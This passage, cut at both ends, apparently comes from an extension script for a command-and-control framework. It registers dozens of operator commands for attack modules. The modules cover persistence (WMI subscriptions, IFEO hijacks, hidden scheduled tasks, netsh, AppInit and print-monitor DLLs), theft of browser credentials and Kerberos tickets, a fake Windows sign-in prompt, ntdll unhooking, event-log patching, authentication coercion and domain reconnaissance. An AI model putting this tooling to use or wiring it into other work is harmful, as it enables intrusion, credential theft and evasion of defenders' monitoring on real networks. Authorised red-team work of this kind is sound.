cmd_printspoofer.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["command"], parsed_json["pipe"], parsed_json["timeout"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "printspoofer")}" ${params}`, "BOF: printspoofer");
});

var cmd_wmisubscription = ax.create_command("bof-wmisubscription", "Create or remove a permanent WMI event subscription", "bof-wmisubscription Updater \"cmd.exe /c calc.exe\"");
cmd_wmisubscription.addArgString("name", true, "Filter/consumer/binding name");
cmd_wmisubscription.addArgString("command", true, "Command line, or remove");
cmd_wmisubscription.addArgString("filter", "Custom WQL event filter", "");
cmd_wmisubscription.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["name"], parsed_json["command"], parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wmisubscription")}" ${params}`, "BOF: wmisubscription");
});

var cmd_ifeo = ax.create_command("bof-ifeo", "Image File Execution Options debugger hijack", "bof-ifeo sethc.exe \"C:\\Windows\\System32\\cmd.exe\"");
cmd_ifeo.addArgString("exe", true, "Target image name");
cmd_ifeo.addArgString("command", true, "Debugger command line, or remove");
cmd_ifeo.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["exe"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ifeo")}" ${params}`, "BOF: ifeo");
});

var cmd_ghost_task = ax.create_command("bof-ghost-task", "Register a scheduled task then hide it with a restrictive DACL", "bof-ghost-task Updater C:\\Windows\\System32\\cmd.exe /c calc.exe");
cmd_ghost_task.addArgString("name", true, "Task name in the root folder");
cmd_ghost_task.addArgString("command", true, "Executable to run, or remove");
cmd_ghost_task.addArgString("args", "Command arguments", "");
cmd_ghost_task.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["name"], parsed_json["command"], parsed_json["args"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ghost-task")}" ${params}`, "BOF: ghost-task");
});

var cmd_printmonitor = ax.create_command("bof-printmonitor", "Register a print monitor DLL and optionally restart the Spooler", "bof-printmonitor AcmeMon C:\\Windows\\Temp\\acmemon.dll");
cmd_printmonitor.addArgString("name", true, "Monitor registry name");
cmd_printmonitor.addArgString("dll", true, "Monitor DLL path, or remove");
cmd_printmonitor.addArgString("restart", "restart or norestart", "restart");
cmd_printmonitor.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["name"], parsed_json["dll"], parsed_json["restart"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "printmonitor")}" ${params}`, "BOF: printmonitor");
});

var cmd_patchwow64 = ax.create_command("bof-patchwow64", "Restore executable sections of a WOW64 module from disk", "bof-patchwow64 1234");
cmd_patchwow64.addArgString("target", true, "Target PID or process name");
cmd_patchwow64.addArgString("dll", "Clean DLL path (empty = target's wow64cpu.dll)", "");
cmd_patchwow64.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["target"], parsed_json["dll"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "patchwow64")}" ${params}`, "BOF: patchwow64");
});

var cmd_handlestrip = ax.create_command("bof-handlestrip", "Close foreign PROCESS_VM_READ handles into this process", "bof-handlestrip");
cmd_handlestrip.addArgString("mode", "Empty for PROCESS_VM_READ only, all for any access", "");
cmd_handlestrip.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "handlestrip")}" ${params}`, "BOF: handlestrip");
});

var cmd_aclprotect = ax.create_command("bof-aclprotect", "Restrict this process DACL to SYSTEM (or restore)", "bof-aclprotect protect");
cmd_aclprotect.addArgString("mode", "protect or restore", "protect");
cmd_aclprotect.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "aclprotect")}" ${params}`, "BOF: aclprotect");
});


/* ------------------------------------------------------------------ */
/* Added BOF commands                                                  */
/* ------------------------------------------------------------------ */

var cmd_installedpatches = ax.create_command("bof-installedpatches", "List installed KB patches from the registry", "bof-installedpatches");
cmd_installedpatches.addArgString("filter", "Optional KB substring filter", "");
cmd_installedpatches.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "installedpatches")}" ${params}`, "BOF: installedpatches");
});

var cmd_namedpipeserver = ax.create_command("bof-namedpipeserver", "List named pipe servers and flag permissive DACLs", "bof-namedpipeserver");
cmd_namedpipeserver.addArgString("filter", "Optional pipe name filter", "");
cmd_namedpipeserver.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "namedpipeserver")}" ${params}`, "BOF: namedpipeserver");
});

var cmd_envvarhunt = ax.create_command("bof-envvarhunt", "Hunt credential-ish environment variables in all processes", "bof-envvarhunt");
cmd_envvarhunt.addArgString("keywords", "Comma-separated keyword list (empty = default)", "");
cmd_envvarhunt.addArgInt("reveal", "1 to print values instead of redacting", 0);
cmd_envvarhunt.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["keywords"], parsed_json["reveal"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "envvarhunt")}" ${params}`, "BOF: envvarhunt");
});

var cmd_tokenlist = ax.create_command("bof-tokenlist", "List unique process tokens with user, integrity and session", "bof-tokenlist");
cmd_tokenlist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tokenlist")}"`, "BOF: tokenlist");
});

var cmd_icmpscan = ax.create_command("bof-icmpscan", "ICMP sweep of an IP, CIDR or address range", "bof-icmpscan 192.168.1.0/24");
cmd_icmpscan.addArgString("target", "IP, CIDR or start-end range", "", true);
cmd_icmpscan.addArgInt("timeout", "Per-host timeout in milliseconds", 1000);
cmd_icmpscan.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["target"], parsed_json["timeout"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "icmpscan")}" ${params}`, "BOF: icmpscan");
});

var cmd_rpcmap = ax.create_command("bof-rpcmap", "Enumerate a remote RPC endpoint mapper", "bof-rpcmap dc01.corp.local");
cmd_rpcmap.addArgString("host", "Target host", "", true);
cmd_rpcmap.addArgString("port", "Endpoint mapper port", "135");
cmd_rpcmap.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["host"], parsed_json["port"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "rpcmap")}" ${params}`, "BOF: rpcmap");
});

var cmd_dfscoerce = ax.create_command("bof-dfscoerce", "MS-DFSNM NetrDfsRemoveStdRoot authentication coercion", "bof-dfscoerce dc01.corp.local 10.0.0.5");
cmd_dfscoerce.addArgString("target", "Target DC or DFS server", "", true);
cmd_dfscoerce.addArgString("listener", "Listener IP that receives the SMB auth", "", true);
cmd_dfscoerce.addArgString("share", "Namespace share name used in the call", "share");
cmd_dfscoerce.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,cstr", [parsed_json["target"], parsed_json["listener"], parsed_json["share"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dfscoerce")}" ${params}`, "BOF: dfscoerce");
});

var cmd_porthunt = ax.create_command("bof-porthunt", "Multi-target TCP port sweep from a host file", "bof-porthunt C:\\hosts.txt 445,3389");
cmd_porthunt.addArgString("file", "File with one host per line", "", true);
cmd_porthunt.addArgString("ports", "Ports, e.g. 80,443,22-25", "", true);
cmd_porthunt.addArgInt("timeout", "Per-port timeout in milliseconds", 500);
cmd_porthunt.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["file"], parsed_json["ports"], parsed_json["timeout"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "porthunt")}" ${params}`, "BOF: porthunt");
});

var cmd_tgtdeleg = ax.create_command("bof-tgtdeleg", "Extract a krbtgt ticket through Kerberos delegation", "bof-tgtdeleg dc01.corp.local");
cmd_tgtdeleg.addArgString("target", "Target host or explicit SPN", "cifs/localhost");
cmd_tgtdeleg.addArgInt("export", "1 to print the KRB-CRED as base64", 0);
cmd_tgtdeleg.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["target"], parsed_json["export"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tgtdeleg")}" ${params}`, "BOF: tgtdeleg");
});

var cmd_ptt = ax.create_command("bof-ptt", "Submit a KRB-CRED or AP-REQ to a logon session", "bof-ptt <base64|file>");
cmd_ptt.addArgString("ticket", "Base64 KRB-CRED/AP-REQ or a file path", "", true);
cmd_ptt.addArgString("logonid", "Target logon ID (empty or 0 = current)", "");
cmd_ptt.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["ticket"], parsed_json["logonid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "ptt")}" ${params}`, "BOF: ptt");
});

var cmd_dpapi_chrome_v20 = ax.create_command("bof-dpapi-chrome-v20", "Decrypt Chrome/Edge v20 app-bound credentials", "bof-dpapi-chrome-v20 all");
cmd_dpapi_chrome_v20.addArgString("browser", "chrome, edge or all", "all");
cmd_dpapi_chrome_v20.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["browser"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dpapi-chrome-v20")}" ${params}`, "BOF: dpapi-chrome-v20");
});

var cmd_credphish = ax.create_command("bof-credphish", "Show the native credential dialog and capture input", "bof-credphish");
cmd_credphish.addArgString("caption", "Dialog caption", "Windows Security");
cmd_credphish.addArgString("message", "Dialog message", "Please sign in to continue.");
cmd_credphish.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr", [parsed_json["caption"], parsed_json["message"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "credphish")}" ${params}`, "BOF: credphish");
});

var cmd_serviceperms = ax.create_command("bof-serviceperms", "Find writable service binaries and weak service DACLs", "bof-serviceperms");
cmd_serviceperms.addArgString("filter", "Optional service name filter", "");
cmd_serviceperms.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "serviceperms")}" ${params}`, "BOF: serviceperms");
});

var cmd_unquotedpaths = ax.create_command("bof-unquotedpaths", "Find unquoted service paths with writable gap directories", "bof-unquotedpaths");
cmd_unquotedpaths.addArgString("filter", "Optional service name filter", "");
cmd_unquotedpaths.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["filter"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "unquotedpaths")}" ${params}`, "BOF: unquotedpaths");
});

var cmd_tokenimpersonate = ax.create_command("bof-tokenimpersonate", "Impersonate a process token and optionally run a command", "bof-tokenimpersonate 1234 \"cmd.exe /c whoami\"");
cmd_tokenimpersonate.addArgInt("pid", "Process ID to steal the token from", 0);
cmd_tokenimpersonate.addArgString("command", "Optional command to launch as the token", "");
cmd_tokenimpersonate.addArgInt("primary", "1 to use CreateProcessAsUser with a primary token", 0);
cmd_tokenimpersonate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,int", [parsed_json["pid"], parsed_json["command"], parsed_json["primary"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "tokenimpersonate")}" ${params}`, "BOF: tokenimpersonate");
});

var cmd_namedpipeimpersonate = ax.create_command("bof-namedpipeimpersonate", "Impersonate a named-pipe client and report its identity", "bof-namedpipeimpersonate mypipe");
cmd_namedpipeimpersonate.addArgString("pipe", "Pipe name (without \\\\.\\pipe\\)", "", true);
cmd_namedpipeimpersonate.addArgInt("timeout", "Accept timeout in milliseconds", 30000);
cmd_namedpipeimpersonate.addArgString("command", "Optional command to run as the client", "");
cmd_namedpipeimpersonate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int,cstr", [parsed_json["pipe"], parsed_json["timeout"], parsed_json["command"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "namedpipeimpersonate")}" ${params}`, "BOF: namedpipeimpersonate");
});

var cmd_pplkill = ax.create_command("bof-pplkill", "Inspect or terminate a process, reporting PPL protection", "bof-pplkill 1234");
cmd_pplkill.addArgInt("pid", "Target PID (0 = enumerate protected processes)", 0);
cmd_pplkill.addArgInt("force", "Reserved; unsafe kernel writes are never performed", 0);
cmd_pplkill.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,int", [parsed_json["pid"], parsed_json["force"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "pplkill")}" ${params}`, "BOF: pplkill");
});

var cmd_patchntdll = ax.create_command("bof-patchntdll", "Restore hooked ntdll syscall stubs from disk", "bof-patchntdll");
cmd_patchntdll.addArgString("functions", "Comma-separated export list (empty = default set)", "");
cmd_patchntdll.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["functions"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "patchntdll")}" ${params}`, "BOF: patchntdll");
});

var cmd_evtxpatch = ax.create_command("bof-evtxpatch", "Inspect wevtsvc.dll or apply a confirmed guided patch", "bof-evtxpatch 0");
cmd_evtxpatch.addArgInt("pid", "EventLog host PID (0 = auto-detect)", 0);
cmd_evtxpatch.addArgString("rva", "RVA to patch (hex); empty = detection only", "");
cmd_evtxpatch.addArgString("confirm", "Literal I_UNDERSTAND to allow patching", "");
cmd_evtxpatch.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,cstr", [parsed_json["pid"], parsed_json["rva"], parsed_json["confirm"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "evtxpatch")}" ${params}`, "BOF: evtxpatch");
});

var cmd_bitsjob = ax.create_command("bof-bitsjob", "Create a BITS job with a notification command line", "bof-bitsjob \"C:\\Windows\\Temp\\p.exe\"");
cmd_bitsjob.addArgString("command", "Command run on transfer completion/error (empty with remove=1)", "");
cmd_bitsjob.addArgString("jobname", "BITS display name", "BOF Update");
cmd_bitsjob.addArgInt("remove", "1 to cancel matching jobs", 0);
cmd_bitsjob.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["command"], parsed_json["jobname"], parsed_json["remove"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "bitsjob")}" ${params}`, "BOF: bitsjob");
});

var cmd_netshpersistence = ax.create_command("bof-netshpersistence", "Register a netsh helper DLL for persistence", "bof-netshpersistence C:\\Windows\\Temp\\h.dll");
cmd_netshpersistence.addArgString("dll", "Helper DLL path (empty with remove=1)", "");
cmd_netshpersistence.addArgString("name", "Registry value name", "bof");
cmd_netshpersistence.addArgInt("remove", "1 to delete the value", 0);
cmd_netshpersistence.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["dll"], parsed_json["name"], parsed_json["remove"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "netshpersistence")}" ${params}`, "BOF: netshpersistence");
});

var cmd_appinit = ax.create_command("bof-appinit", "Add or remove an AppInit_DLLs entry", "bof-appinit C:\\Windows\\Temp\\h.dll");
cmd_appinit.addArgString("dll", "DLL path (or the entry to remove)", "", true);
cmd_appinit.addArgInt("remove", "1 to remove the DLL from the list", 0);
cmd_appinit.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["dll"], parsed_json["remove"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "appinit")}" ${params}`, "BOF: appinit");
});

var cmd_pebwalk = ax.create_command("bof-pebwalk", "Walk a process PEB: image, command line, environment, modules", "bof-pebwalk 1234 all");
cmd_pebwalk.addArgInt("pid", "Target process ID", 0);
cmd_pebwalk.addArgString("mode", "image, cmd, env, modules or all", "all");
cmd_pebwalk.addArgInt("reveal", "1 to print environment values", 0);
cmd_pebwalk.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,int", [parsed_json["pid"], parsed_json["mode"], parsed_json["reveal"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "pebwalk")}" ${params}`, "BOF: pebwalk");
});

var cmd_pipeexec = ax.create_command("bof-pipeexec", "Impersonate a named-pipe client and run a command", "bof-pipeexec mypipe \"cmd.exe /c whoami\"");
cmd_pipeexec.addArgString("pipe", "Pipe name (without \\\\.\\pipe\\)", "");
cmd_pipeexec.addArgString("command", "Command to run as the client", "cmd.exe /c whoami");
cmd_pipeexec.addArgInt("timeout", "Accept timeout in milliseconds", 60000);
cmd_pipeexec.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["pipe"], parsed_json["command"], parsed_json["timeout"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "pipeexec")}" ${params}`, "BOF: pipeexec");
});

var cmd_syscallstub = ax.create_command("bof-syscallstub", "Resolve syscall numbers and emit/patch direct stubs", "bof-syscallstub");
cmd_syscallstub.addArgString("functions", "Comma-separated export list (empty = default set)", "");
cmd_syscallstub.addArgInt("patch", "1 to write the stubs into this process", 0);
cmd_syscallstub.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int", [parsed_json["functions"], parsed_json["patch"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "syscallstub")}" ${params}`, "BOF: syscallstub");
});

/* ------------------------------------------------------------------ */
/* Second batch: memory, kernel, ETW and forensic artifacts            */
/* ------------------------------------------------------------------ */

var cmd_heapwalk = ax.create_command("bof-heapwalk", "Walk a process heap and print ASCII/UTF-16 strings", "bof-heapwalk 1234 6 200");
cmd_heapwalk.addArgInt("pid", "Target process ID", 0);
cmd_heapwalk.addArgInt("minlen", "Minimum string length", 6);
cmd_heapwalk.addArgInt("max", "Maximum strings to print", 200);
cmd_heapwalk.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,int,int", [parsed_json["pid"], parsed_json["minlen"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "heapwalk")}" ${params}`, "BOF: heapwalk");
});

var cmd_heapsniff = ax.create_command("bof-heapsniff", "Scan heap memory for credential/URL/token-like strings", "bof-heapsniff 1234 password,token,http* 100");
cmd_heapsniff.addArgInt("pid", "Target process ID", 0);
cmd_heapsniff.addArgString("patterns", "Comma-separated glob patterns (empty = default set)", "");
cmd_heapsniff.addArgInt("max", "Maximum matches to print", 100);
cmd_heapsniff.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,int", [parsed_json["pid"], parsed_json["patterns"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "heapsniff")}" ${params}`, "BOF: heapsniff");
});

var cmd_threadlist = ax.create_command("bof-threadlist", "List threads with start address, state and TEB", "bof-threadlist 1234");
cmd_threadlist.addArgInt("pid", "Target process ID", 0);
cmd_threadlist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int", [parsed_json["pid"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "threadlist")}" ${params}`, "BOF: threadlist");
});

var cmd_vamap = ax.create_command("bof-vamap", "Map a process virtual address space (rwx/image/mapped/private)", "bof-vamap 1234 all 500");
cmd_vamap.addArgInt("pid", "Target process ID", 0);
cmd_vamap.addArgString("filter", "all, rwx, image, mapped or private", "all");
cmd_vamap.addArgInt("max", "Maximum regions to print", 500);
cmd_vamap.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,int", [parsed_json["pid"], parsed_json["filter"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "vamap")}" ${params}`, "BOF: vamap");
});

var cmd_stacktrace = ax.create_command("bof-stacktrace", "Walk a remote thread stack with dbghelp", "bof-stacktrace 1234 5678 32");
cmd_stacktrace.addArgInt("pid", "Target process ID", 0);
cmd_stacktrace.addArgInt("tid", "Target thread ID", 0);
cmd_stacktrace.addArgInt("max", "Maximum frames", 32);
cmd_stacktrace.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,int,int", [parsed_json["pid"], parsed_json["tid"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "stacktrace")}" ${params}`, "BOF: stacktrace");
});

/* bof-pebdump is the same object as bof-pebwalk; pid 0 means this process. */
var cmd_pebdump = ax.create_command("bof-pebdump", "Dump a PEB (image, command line, environment, modules, flags)", "bof-pebdump 0 all");
cmd_pebdump.addArgInt("pid", "Target process ID (0 = current)", 0);
cmd_pebdump.addArgString("mode", "image, cmd, env, modules, flags or all", "all");
cmd_pebdump.addArgInt("reveal", "1 to print environment values", 0);
cmd_pebdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("int,cstr,int", [parsed_json["pid"], parsed_json["mode"], parsed_json["reveal"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "pebwalk")}" ${params}`, "BOF: pebdump");
});

var cmd_lsaplugins = ax.create_command("bof-lsaplugins", "List LSA authentication/notification packages and lsass modules", "bof-lsaplugins");
cmd_lsaplugins.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "lsaplugins")}"`, "BOF: lsaplugins");
});

var cmd_secpackages = ax.create_command("bof-secpackages", "Enumerate SSPI security packages and capabilities", "bof-secpackages");
cmd_secpackages.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "secpackages")}"`, "BOF: secpackages");
});

var cmd_cbtables = ax.create_command("bof-cbtables", "Map the user-mode hook surface (WNDPROC owners, AppInit, hook modules)", "bof-cbtables");
cmd_cbtables.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "cbtables")}"`, "BOF: cbtables");
});

var cmd_sysinfodump = ax.create_command("bof-sysinfodump", "Low-level NtQuerySystemInformation system sweep", "bof-sysinfodump");
cmd_sysinfodump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sysinfodump")}"`, "BOF: sysinfodump");
});

var cmd_objectdir = ax.create_command("bof-objectdir", "Walk the NT object-manager namespace", "bof-objectdir \\Device 2 200");
cmd_objectdir.addArgString("path", "Object path (empty = root)", "");
cmd_objectdir.addArgInt("depth", "Recursion depth", 2);
cmd_objectdir.addArgInt("max", "Maximum entries", 200);
cmd_objectdir.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,int,int", [parsed_json["path"], parsed_json["depth"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "objectdir")}" ${params}`, "BOF: objectdir");
});

var cmd_kernelobjects = ax.create_command("bof-kernelobjects", "Count kernel objects by type", "bof-kernelobjects");
cmd_kernelobjects.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "kernelobjects")}"`, "BOF: kernelobjects");
});

var cmd_wpadcheck = ax.create_command("bof-wpadcheck", "Show proxy/WPAD configuration and resolve a URL through WPAD", "bof-wpadcheck http://example.com/");
cmd_wpadcheck.addArgString("url", "URL to resolve", "http://example.com/");
cmd_wpadcheck.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["url"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wpadcheck")}" ${params}`, "BOF: wpadcheck");
});

var cmd_dnscache = ax.create_command("bof-dnscache", "Show DNS client cache count and resolver policy", "bof-dnscache");
cmd_dnscache.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dnscache")}"`, "BOF: dnscache");
});

var cmd_iptables = ax.create_command("bof-iptables", "Enumerate WFP filters with IP/port conditions and callouts", "bof-iptables all");
cmd_iptables.addArgString("mode", "all, block, inbound or outbound", "all");
cmd_iptables.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["mode"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "iptables")}" ${params}`, "BOF: iptables");
});

var cmd_wifiprofiles = ax.create_command("bof-wifiprofiles", "List remembered wireless network profiles", "bof-wifiprofiles");
cmd_wifiprofiles.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "wifiprofiles")}"`, "BOF: wifiprofiles");
});

var cmd_arpspoofcheck = ax.create_command("bof-arpspoofcheck", "Check the ARP cache and gateways for poisoning indicators", "bof-arpspoofcheck");
cmd_arpspoofcheck.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "arpspoofcheck")}"`, "BOF: arpspoofcheck");
});

var cmd_dclist = ax.create_command("bof-dclist", "Enumerate domain controllers and trusted-domain DCs", "bof-dclist");
cmd_dclist.addArgString("domain", "Domain name (empty = local domain)", "");
cmd_dclist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["domain"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "dclist")}" ${params}`, "BOF: dclist");
});

var cmd_oumap = ax.create_command("bof-oumap", "Dump the OU tree with GPO links and inheritance state", "bof-oumap");
cmd_oumap.addArgString("base", "Base DN (empty = domain naming context)", "");
cmd_oumap.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["base"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "oumap")}" ${params}`, "BOF: oumap");
});

var cmd_aclsweep = ax.create_command("bof-aclsweep", "Find AD objects where a principal has dangerous rights", "bof-aclsweep jdoe (objectClass=*) 2000");
cmd_aclsweep.addArgString("principal", "User, group or computer name", "");
cmd_aclsweep.addArgString("filter", "LDAP filter", "(objectClass=*)");
cmd_aclsweep.addArgInt("max", "Maximum objects to scan", 2000);
cmd_aclsweep.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr,cstr,int", [parsed_json["principal"], parsed_json["filter"], parsed_json["max"]]);
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "aclsweep")}" ${params}`, "BOF: aclsweep");
});

var cmd_msadmcs = ax.create_command("bof-msadmcs", "Show msDFSR and msSFU30 attributes (DFSR/SFU config)", "bof-msadmcs");
cmd_msadmcs.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "msadmcs")}"`, "BOF: msadmcs");
});

var cmd_serviceprincipalmap = ax.create_command("bof-serviceprincipalmap", "Map SPNs to accounts, hosts and password ages", "bof-serviceprincipalmap");
cmd_serviceprincipalmap.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "serviceprincipalmap")}"`, "BOF: serviceprincipalmap");
});

var cmd_domainpolicycheck = ax.create_command("bof-domainpolicycheck", "Parse Default Domain/DC policy GptTmpl.inf from SYSVOL", "bof-domainpolicycheck");
cmd_domainpolicycheck.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "domainpolicycheck")}"`, "BOF: domainpolicycheck");
});

var cmd_sidhist = ax.create_command("bof-sidhist", "Audit sIDHistory values and flag foreign/high-value RIDs", "bof-sidhist");
cmd_sidhist.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_alias(id, cmdline, `execute bof "${bof_path(id, "sidhist")}"`, "BOF: sidhist");
});

var cmd_adminsdcheck = ax.create_command("bof-adminsdcheck", "Compare adminCount=1 DACLs with AdminSDHolder", "bof-adminsdcheck");
cmd_adminsdcheck.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
